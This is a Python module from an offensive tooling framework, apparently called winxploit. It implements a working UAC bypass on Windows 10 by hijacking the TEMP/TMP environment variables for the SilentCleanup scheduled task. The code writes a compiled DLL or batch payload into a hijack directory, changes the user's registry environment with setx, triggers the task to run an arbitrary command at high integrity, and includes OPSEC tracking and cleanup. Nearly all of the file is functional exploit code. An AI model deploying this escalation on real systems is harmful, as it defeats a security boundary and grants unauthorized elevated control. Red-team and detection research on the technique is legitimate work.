"""
winxploit.modules.escalation.uac.disk_cleanup - Disk Cleanup UAC Bypass
=========================================================================

Bypasses UAC by abusing the **SilentCleanup** scheduled task or the
**DismHost.exe** DLL hijack path associated with the Windows Disk
Cleanup utility.

The ``SilentCleanup`` task runs ``cleanmgr.exe`` with high integrity and
inherits the user's environment variables (including ``%TEMP%``).  By
modifying the ``TEMP`` environment variable to point to an
attacker-controlled directory and placing a malicious DLL there,
``cleanmgr.exe`` loads the DLL with elevated privileges.

Attack flow:
    1. Save the current ``TEMP`` / ``TMP`` environment variable values.
    2. Set ``TEMP`` and ``TMP`` to an attacker-controlled directory.
    3. Place a payload DLL (e.g., ``dismcore.dll``) in the controlled
       directory.
    4. Trigger the SilentCleanup task:
       ``schtasks /run /tn "\\Microsoft\\Windows\\DiskCleanup\\SilentCleanup"``
    5. ``cleanmgr.exe`` loads the DLL from the hijacked TEMP path.
    6. Cleanup: restore ``TEMP``/``TMP``, remove the DLL.

Prerequisites:
    - User must be in the local Administrators group.
    - Current integrity level must be Medium.
    - ``SilentCleanup`` scheduled task must exist.

Compatible OS: Windows 10

MITRE ATT&CK: T1548.002 (Abuse Elevation Control Mechanism:
               Bypass User Account Control)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# Payload factory integration: generate a real DLL instead of a batch file
# wrapper when MinGW cross-compiler is available on the attack box.
from winxploit.payload.templates.dll_template import (
    compile_dll,
    generate_dll_source,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_SILENT_CLEANUP_TASK = r"\Microsoft\Windows\DiskCleanup\SilentCleanup"

# Multi-locale integrity level patterns for whoami /groups output
_HIGH_INTEGRITY = (
    "high mandatory level",
    "hohe verbindlichkeitsstufe",
    "niveau obligatoire élevé",
    "nivel obligatorio alto",
)
_MEDIUM_INTEGRITY = (
    "medium mandatory level",
    "mittlere verbindlichkeitsstufe",
    "niveau obligatoire moyen",
    "nivel obligatorio medio",
)
_SYSTEM_INTEGRITY = (
    "system mandatory level",
    "systemverbindlichkeitsstufe",
    "niveau obligatoire système",
    "nivel obligatorio del sistema",
)


class DiskCleanupBypass(BaseModule):
    """Bypass UAC by hijacking the SilentCleanup scheduled task's
    environment variables to achieve DLL side-loading with high integrity.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/uac/disk_cleanup"
    description = (
        "UAC bypass via SilentCleanup scheduled task environment "
        "variable hijack and DLL side-loading"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1548/002/",
        "https://www.tiraniddo.dev/2017/05/exploiting-environment-variables-in.html",
        "https://github.com/EncodeGroup/UAC-SilentClean",
    ]
    mitre_attack = ["T1548.002"]
    target_os = ["Windows 10"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Environment variable modification (TEMP/TMP)",
        "DLL file written to disk",
        "Scheduled task execution (SilentCleanup)",
        "Process creation (schtasks, cleanmgr)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # Cleanup state
    _original_temp: str | None
    _original_tmp: str | None
    _hijack_dir: str | None
    _dll_path: str | None

    def __init__(self) -> None:
        self._original_temp = None
        self._original_tmp = None
        self._hijack_dir = None
        self._dll_path = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with high integrity (baked into DLL)",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\uac_bypass.txt",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for the DiskCleanup UAC bypass."""
        try:
            checks_passed, details = await self._preflight_checks(session)
            if not checks_passed:
                return CheckResult.not_vulnerable(details=details)

            # Verify SilentCleanup task exists
            stdout, _, rc = await self._exec(
                session,
                f'schtasks /query /tn "{_SILENT_CLEANUP_TASK}" 2>nul',
            )
            if rc != 0 or "SilentCleanup" not in stdout:
                return CheckResult.not_vulnerable(
                    details="SilentCleanup scheduled task not found",
                )

            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=details + " | SilentCleanup task exists",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the DiskCleanup UAC bypass."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  UAC Bypass -- SilentCleanup / DiskCleanup")
        output_lines.append("=" * 70)
        output_lines.append("")

        command = sanitize_command_arg(self.get_option("COMMAND"))

        try:
            # Pre-flight
            output_lines.append("[*] Running pre-flight checks ...")
            passed, details = await self._preflight_checks(session)
            if not passed:
                return ModuleResult.failure(
                    error=f"Pre-flight check failed: {details}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] {details}")
            output_lines.append("")

            # Step 1: Save current TEMP/TMP values
            output_lines.append("[*] Saving current environment variables ...")
            stdout, _, _ = await self._exec(session, "echo %TEMP%")
            self._original_temp = stdout.strip() if stdout.strip() and "%" not in stdout else None
            stdout, _, _ = await self._exec(session, "echo %TMP%")
            self._original_tmp = stdout.strip() if stdout.strip() and "%" not in stdout else None

            output_lines.append(f"    TEMP = {self._original_temp}")
            output_lines.append(f"    TMP  = {self._original_tmp}")
            output_lines.append("")

            # Step 2: Create hijack directory
            hijack_dir = "C:\\Windows\\Temp\\winxploit_cleanup"
            self._hijack_dir = hijack_dir

            output_lines.append(f"[*] Creating hijack directory: {hijack_dir}")
            await self._exec(session, f'mkdir "{hijack_dir}" 2>nul')
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=hijack_dir,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'rmdir /s /q "{hijack_dir}"',
                    description="Hijack directory for DLL side-loading",
                )
            )

            # Step 3: Create payload
            # Try to generate a real DLL via the payload factory (requires
            # MinGW cross-compiler on the attack box).  If unavailable, fall
            # back to the original batch file wrapper approach.
            import shutil
            import tempfile
            from pathlib import Path

            output_lines.append(f"[*] Payload command: {command}")

            mingw_available = shutil.which("x86_64-w64-mingw32-gcc") is not None
            dll_generated = False

            if mingw_available:
                output_lines.append(
                    "[*] MinGW cross-compiler detected; generating real DLL payload ..."
                )
                dll_path = f"{hijack_dir}\\dismcore.dll"
                self._dll_path = dll_path

                try:
                    dll_source = generate_dll_source(command)
                    with tempfile.NamedTemporaryFile(suffix=".dll", delete=False) as tmp:
                        tmp_dll = Path(tmp.name)
                    compiled = compile_dll(dll_source, tmp_dll, arch="x64")
                    if compiled is not None and compiled.exists():
                        # Upload the compiled DLL to the target
                        dll_bytes = compiled.read_bytes()
                        compiled.unlink(missing_ok=True)
                        import base64 as _b64
                        b64_data = _b64.b64encode(dll_bytes).decode("ascii")
                        temp_b64 = f"{dll_path}.b64"
                        await self._exec(
                            session,
                            f'cmd.exe /c "echo {b64_data} > "{temp_b64}""',
                        )
                        await self._exec(
                            session,
                            f'certutil -decode "{temp_b64}" "{dll_path}" >nul 2>&1',
                        )
                        await self._exec(
                            session, f'del /f /q "{temp_b64}" 2>nul'
                        )
                        output_lines.append(
                            f"[+] Compiled DLL payload deployed: {dll_path}"
                        )
                        dll_generated = True
                    else:
                        tmp_dll.unlink(missing_ok=True)
                        output_lines.append(
                            "[!] DLL compilation failed; falling back to batch wrapper"
                        )
                except Exception as exc:
                    output_lines.append(
                        f"[!] DLL generation error: {exc}; "
                        "falling back to batch wrapper"
                    )
            else:
                output_lines.append(
                    "[*] MinGW not available (install x86_64-w64-mingw32-gcc "
                    "for real DLL payloads); using batch wrapper fallback"
                )

            if not dll_generated:
                # Fallback: original batch file wrapper approach
                bat_path = f"{hijack_dir}\\payload.bat"
                self._dll_path = bat_path  # track for cleanup

                output_lines.append(f"[*] Generating payload wrapper: {bat_path}")

                safe_bat_cmd = command.replace("'", "''")
                await self._exec(
                    session,
                    f'powershell.exe -NoProfile -Command "'
                    f"Set-Content -Path '{bat_path}' -Value '@echo off' -Force; "
                    f"Add-Content -Path '{bat_path}' -Value '{safe_bat_cmd}'"
                    f'"',
                )

            payload_desc = (
                "Compiled DLL payload for DiskCleanup hijack"
                if dll_generated
                else "Payload batch wrapper for DiskCleanup hijack"
            )
            output_lines.append("[+] Payload files created")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=self._dll_path or "",
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{self._dll_path}"',
                    description=payload_desc,
                )
            )
            output_lines.append("")

            # Step 4: Set TEMP/TMP to hijack directory via setx
            # NOTE: setx modifies the user's environment registry key
            # (HKCU\Environment) permanently.  The SilentCleanup scheduled
            # task reads TEMP/TMP from the user registry, so setx IS required
            # for this technique.  The cleanup() method restores the original
            # values.  This registry modification is an OPSEC artifact.
            output_lines.append(
                "[*] Setting TEMP/TMP to hijack directory (via user registry) ..."
            )
            await self._exec(
                session,
                f'setx TEMP "{hijack_dir}" >nul 2>&1',
            )
            await self._exec(
                session,
                f'setx TMP "{hijack_dir}" >nul 2>&1',
            )
            default_temp = r"%USERPROFILE%\AppData\Local\Temp"
            restore_temp = self._original_temp or default_temp
            restore_tmp = self._original_tmp or default_temp
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=r"HKCU\Environment",
                    action=ArtifactAction.MODIFIED,
                    cleanup_command=(
                        f'setx TEMP "{restore_temp}" & '
                        f'setx TMP "{restore_tmp}"'
                    ),
                    description="TEMP/TMP user registry modified by setx for SilentCleanup hijack",
                )
            )
            output_lines.append("[+] Environment variables modified")
            output_lines.append("")

            # Step 5: Trigger SilentCleanup
            output_lines.append("[*] Triggering SilentCleanup scheduled task ...")
            stdout, stderr, rc = await self._exec(
                session,
                f'schtasks /run /tn "{_SILENT_CLEANUP_TASK}"',
            )

            if rc != 0:
                output_lines.append(
                    f"[!] Task trigger returned rc={rc}: "
                    f"{stderr.strip() or stdout.strip()}"
                )
                output_lines.append(
                    "[*] Attempting alternative trigger via cleanmgr ..."
                )
                await self._exec(
                    session,
                    "cmd.exe /c start /b cleanmgr.exe /sagerun:1",
                )
            else:
                output_lines.append("[+] SilentCleanup task triggered")

            # Wait for execution
            await self._exec(session, "ping -n 5 127.0.0.1 >nul")
            output_lines.append("")

            # Step 6: Verify
            if "uac_bypass.txt" in command:
                stdout, _, rc = await self._exec(
                    session,
                    "type C:\\Windows\\Temp\\uac_bypass.txt 2>nul",
                )
                if rc == 0 and stdout.strip():
                    output_lines.append(
                        f"[+] Verification: command ran as {stdout.strip()}"
                    )
                else:
                    output_lines.append(
                        "[*] Verification file not found"
                    )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"DiskCleanup bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  UAC BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "bypass_method": "disk_cleanup",
                "hijack_dir": hijack_dir,
                "command": command,
                "task": _SILENT_CLEANUP_TASK,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1548.002"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore TEMP/TMP and remove hijack directory."""
        success = True

        # Restore environment variables
        if self._original_temp:
            _, _, rc = await self._exec(
                session, f'setx TEMP "{self._original_temp}" >nul 2>&1'
            )
            if rc != 0:
                success = False

        if self._original_tmp:
            _, _, rc = await self._exec(
                session, f'setx TMP "{self._original_tmp}" >nul 2>&1'
            )
            if rc != 0:
                success = False

        # Remove hijack directory and contents
        if self._hijack_dir:
            _, _, rc = await self._exec(
                session, f'rmdir /s /q "{self._hijack_dir}"'
            )
            if rc != 0:
                success = False

        return success

    # ======================================================================
    # Pre-flight checks
    # ======================================================================

    async def _preflight_checks(
        self, session: Any
    ) -> tuple[bool, str]:
        """Run standard UAC bypass pre-flight checks."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0 or not stdout:
            return False, "Unable to enumerate group membership"

        if "S-1-5-32-544" not in stdout:
            return False, "Current user is not in the local Administrators group"

        lower = stdout.lower()
        if any(kw in lower for kw in _HIGH_INTEGRITY):
            return False, "Already running with High integrity"
        if any(kw in lower for kw in _SYSTEM_INTEGRITY):
            return False, "Already running as SYSTEM"

        integrity = "Medium" if any(kw in lower for kw in _MEDIUM_INTEGRITY) else "Unknown"

        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
            'Policies\\System" /v ConsentPromptBehaviorAdmin',
        )
        consent_level = -1
        if rc == 0 and stdout:
            match = re.search(r"ConsentPromptBehaviorAdmin\s+REG_DWORD\s+0x(\w+)", stdout)
            if match:
                consent_level = int(match.group(1), 16)

        if consent_level == 2:
            return False, "ConsentPromptBehaviorAdmin=2 (Always Notify)"

        # Check for Windows 11 (SilentCleanup may not work)
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" '
            '/v CurrentBuildNumber',
        )
        if rc == 0 and stdout:
            match = re.search(r"CurrentBuildNumber\s+REG_SZ\s+(\d+)", stdout)
            if match:
                build = int(match.group(1))
                if build >= 22000:
                    return False, (
                        f"Build {build} detected (Windows 11) -- "
                        f"DiskCleanup bypass may not work"
                    )

        details = (
            f"Prerequisites met: Administrators member, "
            f"{integrity} integrity, consent_level={consent_level}"
        )

        return True, details

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
